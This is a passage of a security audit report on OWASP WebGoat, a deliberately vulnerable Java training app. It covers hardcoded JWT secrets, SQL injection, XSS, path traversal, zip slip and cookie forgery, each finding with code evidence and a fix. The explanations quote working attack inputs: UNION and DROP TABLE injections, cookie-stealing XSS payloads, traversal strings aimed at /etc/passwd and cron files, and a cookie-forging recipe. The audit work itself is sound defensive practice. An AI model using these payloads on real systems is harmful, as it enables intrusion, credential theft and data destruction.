- **Explanation**: The HMAC-SHA256 signing key for all issued tokens is derived from a fixed, in-source list of only five common English words, base64-encoded. Any attacker who can obtain a token (e.g., from `/JWT/secret/gettoken`) can brute-force the key by testing the five candidates (or a standard wordlist) offline in milliseconds. Once the secret is recovered, the attacker can forge arbitrary JWTs — including changing the `username` claim to `WebGoat` or escalating the `Role` claim — and the forged token will be accepted by the `login` endpoint at line 63, since signature verification is the only trust anchor. The key must be a randomly generated value of sufficient entropy (≥256 bits for HS256), stored outside source code.

### [LOW] Insecure random number generator used for secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is not cryptographically secure and its output is predictable. Here it selects which hardcoded secret signs the JWT, so an attacker who can observe a few tokens and knows the source may predict or narrow down the active key. Cryptographic key material must be generated with `java.security.SecureRandom` (and, ideally, not selected from a fixed list at all — see the high-severity finding above).

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC signing key is a static, publicly known constant (merely Base64-encoded, not encrypted). Any attacker who obtains the source, the JAR, or this constant can forge arbitrary JWTs signed with the correct key. This completely breaks the authorization model of the endpoints: an attacker can craft a token with `"admin": "true"` and pass the check at line 202 in `resetVotes`, gaining admin functionality (resetting votes), or mint tokens for any username. Since the key is shared and never rotated, all tokens ever issued remain forgeable. The fix is to generate a per-deployment cryptographically random key stored in secure configuration.

### [MEDIUM] Authentication bypass via substring match on username whitelist
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```java
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is the string `"TomJerrySylvester"` and the check uses `String.contains()` instead of an exact comparison against a set of valid usernames. Any attacker can log in with a username that is a substring of a valid name — e.g. `user=om`, `user=JerryS`, or even `user=e` — and receive a validly signed access token (lines 112–119). The forged identity then passes the same `contains()`-based checks in `getVotes` (line 144) and `vote` (line 180), granting the attacker voting privileges as a non-existent user without knowing any real user's credentials.

### [LOW] Session cookie missing HttpOnly and Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie (a bearer credential granting voting/admin capabilities) is set without `HttpOnly`, `Secure`, or `SameSite` attributes. If any XSS vulnerability exists in the application, client-side JavaScript can exfiltrate the token; the token is also transmitted over plaintext HTTP if the `Secure` flag is absent. The same issue applies to the empty cookie at line 125.

### [LOW] JWT issued without expiration claim
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
```
- **Explanation**: The token sets only an `iat` claim (incorrectly set 10 days in the future) and no `exp` claim. Since the parser (lines 141, 177, 200) does not enforce any expiry, a stolen token remains valid forever, making theft (e.g., via the missing cookie flags above) a persistent compromise. Tokens should carry a short `exp` claim that is enforced at verification time.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection via attacker-controlled JWT `kid` header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken directly from the JWT header, which is fully attacker-controlled (the header is base64-decoded by the attacker before signing, so it can contain arbitrary content). It is concatenated into the SQL query without parameterization. An attacker crafts a token whose header contains e.g. `"kid": "x' UNION SELECT 'c2VjcmV0' --"` (or uses `UNION SELECT`/blind techniques) to control which key the parser uses to verify the signature. Since the attacker also chooses the key, they can sign an arbitrary token with `username: Tom` and have it pass verification, achieving full authentication bypass — the endpoint grants success only for a verified `Tom` claim. Additionally, the raw `SQLException` message is echoed back to the user at line 88 (`failed(this).output(errorMessage[0])`), which can leak database schema details useful for crafting the injection (CWE-209). The fix is to use a `PreparedStatement` with a bound parameter for `kid` and to not return raw exception messages to the client.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Admin password written to application logs (sensitive data exposure)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
this.password = UUID.randomUUID().toString();
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The constructor generates an admin password and writes it into the application log. Although Base64-encoded, this is not encryption — anyone who can read the logs (log aggregation systems, support staff, CI/CD log output, shared log files, or an attacker who achieves any log-read/log-bleed capability) can trivially decode it and obtain valid admin credentials for the `/LogSpoofing/log-bleeding` endpoint. The endpoint at line 43 accepts this password as the sole authentication factor, so disclosure of the log entry grants full admin access. Credentials should never be logged; if a bootstrap secret must be communicated, use a secure out-of-band channel.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [HIGH] Reflected XSS via insufficient HTML filtering of user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-34`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The attacker-controlled `username` parameter is converted into HTML (`\n` → `<br/>`) and reflected back verbatim in the `AttackResult.output`, which the WebGoat UI renders as HTML in the browser. The only sanitization is a blocklist for the literal strings `<p>` and `<div>`, which does not stop other active HTML/JS payloads. An attacker can submit `username=<img src=x onerror=alert(document.cookie)>admin` (containing a newline before the payload so `<br/>` precedes it, satisfying the `indexOf` check on line 31) and the payload is stored in the result and executed in the victim's browser session when the result is displayed — enabling session/cookie theft or actions in the context of the logged-in user. Note that `<script>` tags, event-handler attributes, `<iframe>`, `<svg onload=...>`, etc., all pass the filter. The correct fix is to HTML-encode the output (contextual output encoding) rather than filtering specific tags on input.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [HIGH] Exposure of password-derived hash with predictable static salt (offline cracking)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:18`
- **CWE**: CWE-200 (Exposure of Sensitive Information), CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```
  private String userHash;
...
    this.userHash = genUserHash(user.getUsername(), user.getPassword(), passwordSalt);
...
    // salting is good, but static & too predictable ... short too for a salt
    String salted = password + passwordSalt + username;
    byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
    return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: The `DisplayUser` object, described as a display version of the user "for admins to view user attributes", carries a `userHash` field that is a deterministic, salted hash of the user's actual password (line 25). Because the class is annotated with Lombok `@Getter`, the hash is exposed to anything that serializes or renders this object (e.g., a JSON admin endpoint). The salt is a single static, predictable, short value shared across all users (line 35), so an attacker who obtains the hash for a known username can brute-force or precompute the password offline without per-user salt uncertainty. Combined with broken access control on the endpoint serving this object, this leaks a crackable password verifier for every user, leading to account takeover. Additionally, a fast single-iteration SHA-256 digest is used for password material instead of a memory-hard KDF (bcrypt/Argon2/PBKDF2), making large-scale cracking feasible.

### [MEDIUM] Password hashed with fast, single-iteration SHA-256 instead of a password-hashing KDF
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```
    MessageDigest md = MessageDigest.getInstance("SHA-256");
    String salted = password + passwordSalt + username;
    byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
```
- **Explanation**: Raw SHA-256 is a fast general-purpose hash; it is not suitable for protecting passwords. Modern GPUs can compute billions of SHA-256 hashes per second, so once the `userHash` value is disclosed (see the exposure issue above), an attacker can brute-force weak-to-moderate passwords in seconds to minutes. A deliberately slow, salted KDF (Argon2id, bcrypt, scrypt, or PBKDF2 with high iteration count) should be used instead.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization on user creation endpoint (mass assignment of admin role)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-84`
- **CWE**: CWE-862 (Missing Authorization) / CWE-915 (Mass Assignment)
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
```
- **Explanation**: The `POST /access-control/users` endpoint persists a fully attacker-controlled `User` object with no authorization check whatsoever — any authenticated (or in this application, potentially unauthenticated) user can invoke it. Because the request body is bound directly to the `User` entity, an attacker can also set privileged fields such as the `admin` flag (e.g. `POST {"username":"hacker","password":"x","admin":true}`), escalating to administrator. Note that the "fixed" variant `access-control/users-admin-fix` is mapped to the same handler, so the authorization check present in `usersFixed()` (line 67) is trivially bypassed by sending the request to the non-fixed path. Impact: complete privilege escalation within the application.

### [MEDIUM] Unauthorized disclosure of all user records including password hashes
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-48` and `:50-59`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  List<User> allUsers = userRepository.findAllUsers();
  ...
  displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
```java
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
```
- **Explanation**: Both `GET /access-control/users` endpoints enumerate every user in the system with no ownership or role check (contrast with `usersFixed()`, which does verify `isAdmin()`). The `DisplayUser` objects are constructed with `PASSWORD_SALT_SIMPLE`, exposing each user's salted password hash to any caller of the JSON endpoint. An attacker can harvest these hashes and crack them offline to take over other accounts. The admin-only variant at line 70 (`PASSWORD_SALT_ADMIN`) confirms the hashes are meant to be protected, yet the non-admin endpoints leak them freely.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Unvalidated Open Redirect
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The controller takes an attacker-controlled `url` request parameter and passes it directly into the Spring `redirect:` view name without any validation (no allow-list of trusted hosts, no scheme check, no same-origin verification). An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` and distribute it; when a victim clicks it, the application responds with a 302 redirect to the attacker-controlled site. Because the redirect originates from the trusted application's domain, this can be abused for phishing, malware delivery, or to lend credibility to malicious links (e.g., in OAuth/token-referrer-style attacks). Note: even though this endpoint is intentionally vulnerable for the WebGoat lesson, the code as shown is a genuine open redirect exploitable by any unauthenticated user of the deployed instance.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal via user-controlled `fullName` in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:41`
- **CWE**: CWE-22
- **Evidence**:
```java
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The `fullName` request parameter is fully attacker-controlled and is passed unvalidated into the upload-handling logic (`execute`/`getProfilePicture` in `ProfileUploadBase`), which uses it to construct the destination path under the WebGoat home directory. There is no sanitization, canonicalization, or check that the resolved path stays within the intended upload directory. An attacker can supply a value such as `../../../../../etc/passwd` (or on Windows `..\..\..\webapps\app\shell.jsp`) to write the uploaded file to arbitrary locations reachable by the server process — enabling overwriting of configuration files, dropping web shells into web-servable directories, or overwriting other users' profile pictures. The companion `GET /PathTraversal/profile-picture` endpoint then reads back the file at the attacker-influenced location, completing a write-then-read path traversal primitive. Note: while this is an intentionally vulnerable WebGoat lesson endpoint, the weakness is real and exploitable against a running instance by any authenticated user.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in File Upload (Arbitrary File Write)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is attacker-controlled and is used directly as the file name in `new File(uploadDirectory, fullName)`. There is no validation or canonicalization before writing. An attacker can supply a name such as `../../../../../etc/cron.d/pwned` or `..\\..\\webapps\\app\\shell.jsp` to create/overwrite arbitrary files anywhere on the filesystem with fully attacker-controlled content (`file.getBytes()`). This can lead to remote code execution (e.g., overwriting startup scripts, cron jobs, or webapp files) or denial of service by corrupting critical files. The traversal detection at lines 55 and 78-83 only affects the lesson's success/failure feedback after the write has already occurred — the file is written before any check, so the vulnerability is exploited regardless of the result returned.

### [MEDIUM] Path Traversal in User Directory Creation and Recursive Deletion
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70-74`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: The `username` value is concatenated into a filesystem path without sanitization. If an attacker can influence `username` (e.g., during registration or by supplying a crafted value to the endpoint that calls `execute`), a value like `../../otherUser` or `../../importantData` causes `FileSystemUtils.deleteRecursively` to delete an arbitrary directory tree outside the intended upload area, and `Files.createDirectories` to create directories at arbitrary locations. This enables denial of service (destructive deletion of server data) and manipulation of the filesystem layout.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [MEDIUM] Incomplete blacklist sanitization allows path traversal bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22 (also CWE-184, Incomplete List of Disallowed Inputs)
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal is a single, non-repeated removal of the literal string `"../"` from the user-controlled `fullName` parameter. Because the removal is applied only once (not in a loop until stable), an attacker can craft input that reconstitutes `../` after the replacement. For example, submitting `fullName=....//....//etc/passwd` or `..././..././etc/passwd` causes the sanitizer to strip the inner `../` sequences and leave valid `../` traversal components in the resulting path. The sanitized value is then passed to `super.execute(...)`, which writes/uploads the file under a path derived from this value, allowing an attacker to write files to arbitrary locations relative to the WebGoat home directory (e.g., overwriting other users' profiles or planting files elsewhere on the server). A whitelist-based filename validation (e.g., allowing only alphanumeric names without path separators) or canonicalization with `Path.normalize()` followed by a prefix check would be required to properly mitigate this.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path Traversal / Arbitrary File Read via URL-encoded input bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-23 (Improper Limitation of a Pathname to a Restricted Directory, 'Path Traversal')
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist check operates on the *raw* query string (`request.getQueryString()`), which is still URL-encoded, while the file path is built from the *decoded* parameter (`request.getParameter("id")`). An attacker bypasses the filter by URL-encoding the traversal sequence, e.g. `GET /PathTraversal/random-picture?id=%2e%2e%2fpath-traversal-secret.jpg` (or `..%2f..%2f..%2fetc%2fpasswd.jpg`-style paths). The decoded `id` becomes `../path-traversal-secret.jpg`, and `new File(catPicturesDirectory, id + ".jpg")` resolves outside `catPicturesDirectory`. The file contents are then returned in the HTTP response body (lines 103-112), yielding arbitrary file read (any file whose path ends in `.jpg`, including the secret file placed one directory up at `PathTraversal/path-traversal-secret.jpg`). Reading the secret file directly defeats the access control on the `/PathTraversal/random` endpoint, since the "secret" is merely the SHA-512 hash of the (non-secret) username, which any attacker can compute themselves.

### [LOW] Filesystem directory listing disclosure in error path
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-548 (Exposure of Information Through Directory Listing)
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the response body enumerates all files in the resolved file's parent directory. Combined with the traversal bypass above (or simply by requesting non-existent names), an attacker can enumerate directory contents on the server, aiding further exploitation (e.g., discovering sensitive file names and paths).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip – arbitrary file write via unvalidated zip entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:77-82`
- **CWE**: CWE-22
- **Evidence**:
```java
Enumeration<? extends ZipEntry> entries = zip.entries();
while (entries.hasMoreElements()) {
  ZipEntry e = entries.nextElement();
  File f = new File(tmpZipDirectory.toFile(), e.getName());
  InputStream is = zip.getInputStream(e);
  Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
}
```
- **Explanation**: The zip entry name (`e.getName()`) is fully attacker-controlled and is concatenated into a `File` path without any canonicalization or validation. A crafted archive containing entries such as `../../../../etc/passwd`, `../../../webapps/app.jsp`, or `~/.ssh/authorized_keys` causes `Files.copy(..., REPLACE_EXISTING)` to write outside the temporary directory, overwriting arbitrary files with the permissions of the WebGoat process. This is the classic Zip Slip vulnerability and can lead to remote code execution (e.g., overwriting startup scripts, cron files, or application configuration). The correct fix is to validate that the canonical path of each extracted entry starts with the target directory (or use a safe extraction API) before copying.

### [MEDIUM] Path traversal via attacker-controlled upload filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is client-controlled and is used directly in `Path.resolve()`. A request with a filename such as `../../../../tmp/evil.zip` makes the uploaded file contents be written outside the temporary directory (e.g., overwriting an existing file in a writable location). The extension check on line 58 only inspects the filename suffix and does not prevent `..` sequences. The filename should be sanitized to a bare name (e.g., `Paths.get(filename).getFileName()`) or replaced with a server-generated random name.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Forged session cookie — authentication bypass via cookie tampering
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-103`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-345
- **Evidence**:
```java
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
```
- **Explanation**: The `spoof_auth` cookie is the sole authentication credential: `cookieLoginFlow` decodes the cookie value and trusts the resulting username without verifying any MAC, signature, or server-side session state. `EncDec.encode/decode` is a reversible encoding (not a keyed transform), so anyone who observes or guesses the scheme can craft a cookie for any known username — including the privileged `tom` account, which is explicitly blocked in the password flow (lines 66-69) but fully reachable via the cookie flow. An attacker simply sets `spoof_auth=<encode("tom")>` and is authenticated as `tom`. Cookies must carry an integrity-protected, server-validated value (e.g., signed session tokens) rather than an encoded username.

### [LOW] Reflected exception message discloses internal implementation details
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:91-93`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
```
- **Explanation**: The raw exception message from `EncDec.decode` is returned in the HTTP response. An attacker can probe the decoding endpoint with malformed cookie values to elicit internal error details (class names, encoding internals, stack-derived messages), aiding further attacks against the cookie scheme. Return a generic error message instead.

### [LOW] Hardcoded plaintext credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: User credentials, including an `admin` account, are hardcoded in plaintext in the source. Anyone with access to the artifact (JAR/decompiled class) obtains valid credentials, and the `admin` account grants a privileged identity within the application. Credentials should be stored externally (e.g., a credential store with salted hashes), not in source code.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Cookie integrity protected only by reversible encoding with no verification (forgeable values)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327
- **Evidence**:
```
private static final String SALT = RandomStringUtils.randomAlphabetic(10);
...
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
...
decoded = revert(decoded);
return decoded.substring(0, decoded.length() - SALT.length());
```
- **Explanation**: The scheme uses only Base64, hex encoding, and string reversal — all fully reversible transformations — instead of a keyed MAC or signature. The "salt" is meant to prevent forging, but `decode()` never verifies it: it merely strips a fixed-length (10-character) suffix from the end of the decoded string. An attacker who wants to forge a cookie value (e.g., `admin=true`) does not need to know the salt at all. They can simply apply the same public transformations to the string `admin=true` + any 10 filler characters — i.e., `base64(hex(reverse("admin=true" + "AAAAAAAAAA")))` — and the server's `decode()` will strip the last 10 characters and return exactly `admin=true`. This allows complete cookie tampering/privilege escalation (e.g., flipping session role flags stored in the cookie) with no secret knowledge required. The fix is to use an authenticated structure such as an HMAC over the cookie value (e.g., a signed JWT or `@WithMac`-style signed cookie), not obfuscation.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string concatenation of user-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL query and executed via `Statement.executeQuery()`. An attacker can supply a payload such as `Smith' union select userid,user_name,password,cookie,cookie,cookie,userid from user_system_data --` to break out of the string literal, alter the query semantics (UNION-based extraction), and dump arbitrary data from the database, including the `user_system_data` table containing passwords. Since the result set is rendered back in the response (via `SqlInjectionLesson5a.writeTable`), this is a directly exploitable, attacker-controlled SQL injection with full data-exposure impact. Note: this code is intentionally vulnerable as part of the WebGoat training lesson, but the weakness is real and present in the code as written. The fix is to use a `PreparedStatement` with a bound parameter.

### [LOW] Sensitive information disclosed in error/output messages (query and exception details reflected to user)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:59`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
    .build();
```
- **Explanation**: On a SQL error, the raw exception message (including database error details) and the fully constructed query — including the attacker-supplied input — are returned in the HTTP response. This gives attackers direct feedback for refining injection payloads (a classic SQLi error-based oracle) and leaks internal class names and database error text. Errors should be logged server-side and a generic message returned to the client.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection in query built from user-controlled request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is concatenated directly into the SQL statement and executed via `Statement.executeQuery()`. An attacker can submit arbitrary SQL, e.g. `x'; DROP TABLE access_log;--` (which is exactly the lesson's goal — the table gets destroyed) or `' OR '1'='1` to dump all rows of `access_log`. Since the code path also allows destructive statements through the injected string, an attacker can modify or delete data in the lesson database. The fix is to use a `PreparedStatement` with a bound parameter for the LIKE value.

### [MEDIUM] Reflected XSS via unsanitized exception message in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79-82` (also line 91)
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: The raw `SQLException` message is embedded into the response without HTML encoding. Database error messages for this query typically echo the attacker-controlled input back (e.g. HSQLDB includes the offending SQL/text in the error), so an attacker can inject payload such as `x'<script>alert(1)</script>` or an `<img onerror=...>` tag; the resulting SQL error containing the payload is reflected verbatim into the response body and executed in the victim's browser session. Encode all dynamic output (e.g. via OWASP `Encode.forHtml`) before placing it in the response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via string concatenation in PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although a `PreparedStatement` is used, only `Login_Count` is bound as a parameter. The `userid` request parameter (`accountName`) is concatenated directly into the SQL string before the statement is compiled, so the prepared statement provides no protection for it. An attacker can supply `userid=1 or 1=1` (or any boolean/UNION payload, e.g. `userid=1 UNION SELECT ...`) to alter the query logic, dump arbitrary rows from `user_data` (the lesson even requires ≥6 rows to "succeed"), and depending on the underlying database, extract data from other tables via UNION. The `SQLException` handler at lines 100–106 also returns the raw exception message plus the attacker-controlled query back to the client, which assists exploitation (error-based SQL injection) and discloses internal details (database errors, stack-level messages). Impact: full read access to the lesson database tables and information disclosure.

### [LOW] Reflected XSS via attacker-controlled input echoed in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:82`
- **CWE**: CWE-79
- **Evidence**:
```java
.output("Your query was: " + queryString.replace("?", login_count))
```
- **Explanation**: The raw `login_count` (and the query string containing `accountName`) is embedded unescaped into the response output, including inside HTML context (`"<br> Your query was: "`). If the client renders this output as HTML (as the `<br>` tags suggest), an attacker can craft a link or request with `login_count` containing `<img src=x onerror=alert(document.cookie)>` to execute JavaScript in the victim's browser session. Severity is limited because the parameter must also fail/succeed parsing paths that echo it, and WebGoat is a training environment, but the unsanitized reflection of user input into HTML output is a genuine XSS sink.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
